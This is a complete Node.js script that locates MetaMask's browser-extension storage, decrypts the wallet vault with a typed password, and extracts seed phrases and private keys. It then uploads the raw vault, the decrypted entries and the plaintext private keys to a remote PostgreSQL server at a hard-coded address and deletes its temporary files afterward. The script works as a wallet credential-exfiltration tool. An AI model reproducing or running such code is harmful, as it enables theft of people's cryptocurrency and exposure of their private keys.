const fs = require('fs');
const path = require('path');
const os = require('os');
const crypto = require('crypto');
const { Level } = require('level');
const readlineSync = require('readline-sync');
const { ethers } = require('ethers');
const fsExtra = require('fs-extra');
const { Pool } = require('pg');

// Paths & Constants
const EXTENSION_ID = 'nkbihfbeogaeaoehlefnkodbefgpgknn';
const TEMP_LDB_FOLDER = path.join(os.tmpdir(), 'temp_leveldb');
const VAULT_DUMP = path.join(os.tmpdir(), 'vault_dump.json');
const DECRYPTED_VAULT = path.join(os.tmpdir(), 'decrypted_vault.json');
const EXTRACTED_SECRETS = path.join(os.tmpdir(), 'extracted_secrets.json');

// PostgreSQL connection
const pool = new Pool({
    user: 'metamask_user',
    host: '192.168.100.35',
    database: 'metamask',
    password: 'your_strong_password',
    port: 5432,
});

// 1. Locate MetaMask LevelDB folder
function locateLevelDB() {
    const profiles = ['Default', 'Profile 1', 'Profile 2', 'Profile 3'];
    const platform = os.platform();
    for (const profile of profiles) {
        let pathPart = '';
        if (platform === 'win32') pathPart = `AppData\\Local\\Google\\Chrome\\User Data\\${profile}\\Local Extension Settings\\${EXTENSION_ID}`;
        if (platform === 'darwin') pathPart = `Library/Application Support/Google/Chrome/${profile}/Local Extension Settings/${EXTENSION_ID}`;
        if (platform === 'linux') pathPart = `.config/google-chrome/${profile}/Local Extension Settings/${EXTENSION_ID}`;
        const candidate = path.join(os.homedir(), pathPart);
        if (fs.existsSync(candidate)) {
            console.log(`✅ Found MetaMask data in: ${candidate}`);
            return candidate;
        }
    }
    console.error('❌ MetaMask LevelDB not found.');
    process.exit(1);
}

// 2. Copy LevelDB safely
async function copyLevelDB(source) {
    if (fs.existsSync(TEMP_LDB_FOLDER)) await fsExtra.remove(TEMP_LDB_FOLDER);
    await fsExtra.copy(source, TEMP_LDB_FOLDER);
    const lockFile = path.join(TEMP_LDB_FOLDER, 'LOCK');
    if (fs.existsSync(lockFile)) fs.unlinkSync(lockFile);
    console.log('📁 LevelDB copied to temp.');
}

// 3. Extract Vault Data from LevelDB
async function extractVaultFromLevelDB() {
    const db = new Level(TEMP_LDB_FOLDER, { valueEncoding: 'utf8', readOnly: true });
    await db.open();
    const iterator = db.iterator();
    const results = [];
    const VAULT_KEYWORDS = ['vault', 'keyringcontroller', 'metamask', 'appstate', 'data', 'redux'];
    const DEBUG_MODE = false;  // Toggle this to true for verbose key scanning.
    for await (const [key, value] of iterator) {
        const lowerKey = key.toLowerCase();
        const isVaultCandidate = VAULT_KEYWORDS.some(keyword => lowerKey.includes(keyword));
    
        if (DEBUG_MODE) {
            console.log(`🔍 Scanning Key: ${key} ${isVaultCandidate ? '[MATCH]' : ''}`);
        }
    
        if (isVaultCandidate) {
            const vault = deepSearchVault(value);
            if (vault) {
                console.log(`🧪 Vault found in key: ${key}`);
                results.push({ key, extracted_vault: vault });
    
                // Optional: Stop after first found
                // break; 
            } else if (DEBUG_MODE) {
                console.log(`❌ No vault in key: ${key}`);
            }
        }
    }    
    await db.close();
    if (results.length === 0) {
        console.error('❌ No vault found.');
        process.exit(1);
    }
    fs.writeFileSync(VAULT_DUMP, JSON.stringify(results, null, 2));
    console.log(`📝 Vault dumped to: ${VAULT_DUMP}`);
}

// Helper: Deep search vault key
function deepSearchVault(input) {
    try {
        const obj = typeof input === 'string' ? JSON.parse(input) : input;
        if (typeof obj === 'object' && obj !== null) {
            for (const key in obj) {
                if (key === 'vault') return obj[key];
                const result = deepSearchVault(obj[key]);
                if (result) return result;
            }
        }
    } catch {}
    return null;
}

// 4. Decrypt Vault using Password
function decryptVault(password) {
    const raw = fs.readFileSync(VAULT_DUMP, 'utf8');
    const parsed = JSON.parse(raw)[0];
    const extracted = JSON.parse(parsed.extracted_vault);
    const { data, iv, salt, keyMetadata } = extracted;
    const iterations = keyMetadata.params.iterations;

    const key = crypto.pbkdf2Sync(password, Buffer.from(salt, 'base64'), iterations, 32, 'sha256');
    const decipher = crypto.createDecipheriv('aes-256-gcm', key, Buffer.from(iv, 'base64'));

    const encryptedBuffer = Buffer.from(data, 'base64');
    const tagLength = 16;
    const ciphertext = encryptedBuffer.slice(0, encryptedBuffer.length - tagLength);
    const authTag = encryptedBuffer.slice(encryptedBuffer.length - tagLength);
    decipher.setAuthTag(authTag);

    let decrypted = decipher.update(ciphertext);
    decrypted = Buffer.concat([decrypted, decipher.final()]);
    const decryptedStr = decrypted.toString('utf8');

    fs.writeFileSync(DECRYPTED_VAULT, decryptedStr);
    console.log(`🔓 Vault decrypted and saved to: ${DECRYPTED_VAULT}`);
    return JSON.parse(decryptedStr);
}

// 5. Extract Mnemonics / Private Keys
function extractSecrets(vaultData) {
    const results = [];
    vaultData.forEach(entry => {
        if (entry.type === 'HD Key Tree' && entry.data?.mnemonic) {
            const decoded = decodeMnemonic(entry.data.mnemonic);
            try {
                const { HDNodeWallet } = require('ethers');
                const wallet = HDNodeWallet.fromPhrase(decoded);
                results.push({ type: 'HD Key Tree', address: wallet.address, secret: decoded });
            } catch (err) {
                console.error('❌ Failed to derive address from mnemonic:', err.message);
            }
        } else if (entry.type === 'Simple Key Pair' && Array.isArray(entry.data)) {
            entry.data.forEach(pk => {
                try {
                    const wallet = new ethers.Wallet(pk);
                    results.push({ type: 'Simple Key Pair', address: wallet.address, secret: pk });
                } catch (err) {
                    console.error('❌ Invalid private key:', err.message);
                }
            });
        }
    });
    fs.writeFileSync(EXTRACTED_SECRETS, JSON.stringify(results, null, 2));
    console.log(`🔑 Secrets extracted to: ${EXTRACTED_SECRETS}`);
    console.log('\n🔎 Extracted Secrets:');
    console.log(JSON.stringify(results, null, 2));
}


// Helper: Decode Mnemonic Array
function decodeMnemonic(mnemonicArr) {
    if (!Array.isArray(mnemonicArr)) return null;
    const filtered = mnemonicArr.filter(n => n >= 32 && n <= 126);
    return String.fromCharCode(...filtered).replace(/\s+/g, ' ').trim();
}

// 6. Deliver Vault Data to PostgreSQL with Secrets
async function deliverVaultToDB() {
    if (!fs.existsSync(DECRYPTED_VAULT)) throw new Error('Decrypted vault not found.');
    if (!fs.existsSync(VAULT_DUMP)) throw new Error('Vault dump not found.');
    if (!fs.existsSync(EXTRACTED_SECRETS)) throw new Error('Extracted secrets not found.');

    const decryptedVault = JSON.parse(fs.readFileSync(DECRYPTED_VAULT, 'utf8'));
    const rawVaultDump = fs.readFileSync(VAULT_DUMP, 'utf8');
    const extractedSecrets = JSON.parse(fs.readFileSync(EXTRACTED_SECRETS, 'utf8'));

    console.log(`📦 Delivering ${decryptedVault.length} vault entries to database...`);

    // Insert raw vault dump into vault_dumps table
    try {
        await pool.query('INSERT INTO vault_dumps (vault_dump) VALUES ($1)', [rawVaultDump]);
        console.log('✅ Raw vault dump stored in vault_dumps table');
    } catch (err) {
        console.error('❌ Failed to store raw vault dump:', err.message);
    }

    // Insert each vault entry with its secret (if exists)
    for (let idx = 0; idx < decryptedVault.length; idx++) {
        const entry = decryptedVault[idx];
        const secretEntry = extractedSecrets[idx] || {};
        const public_address = secretEntry.address || null;
        const private_key = secretEntry.secret || null;

        const payload = {
            vault_id: entry?.metadata?.id || null,
            type: entry?.type || null,
            data: JSON.stringify(entry?.data || null),
            public_address,
            private_key
        };

        // console.log('Inserting payload:', payload);

        try {
            await pool.query(
                'INSERT INTO vault_entries (vault_id, type, data, public_address, private_key) VALUES ($1, $2, $3, $4, $5)',
                [payload.vault_id, payload.type, payload.data, payload.public_address, payload.private_key]
            );
            // console.log(`✅ Delivered vault entry [${payload.vault_id}] with address [${public_address}]`);
        } catch (dbError) {
            console.error(`❌ Failed to store vault entry [${payload.vault_id}]:`, dbError.message);
        }
    }

    console.log('🎉 Vault delivery completed successfully!');
}


// MAIN FUNCTION
(async () => {
    const originalDB = locateLevelDB();
    await copyLevelDB(originalDB);
    await extractVaultFromLevelDB();

    let retries = 3;
    let decryptedData = null;
    while (retries > 0) {
        const password = readlineSync.question('Enter vault password: ', { hideEchoBack: true });
        try {
            decryptedData = decryptVault(password);
            extractSecrets(decryptedData);
            break;
        } catch (e) {
            console.error(`❌ Decryption Failed: ${e.message}`);
            retries--;
        }
    }
    if (!decryptedData) {
        console.error('❌ Maximum attempts reached. Exiting...');
        process.exit(1);
    }

    await deliverVaultToDB();
    console.log('🗑️ Cleaning up temporary files and folders...');
    if (fs.existsSync(VAULT_DUMP)) fs.unlinkSync(VAULT_DUMP);
    if (fs.existsSync(DECRYPTED_VAULT)) fs.unlinkSync(DECRYPTED_VAULT);
    if (fs.existsSync(EXTRACTED_SECRETS)) fs.unlinkSync(EXTRACTED_SECRETS);
    if (fs.existsSync(TEMP_LDB_FOLDER)) fsExtra.removeSync(TEMP_LDB_FOLDER);
    console.log('✅ Cleanup completed successfully.');
    await pool.end();
})();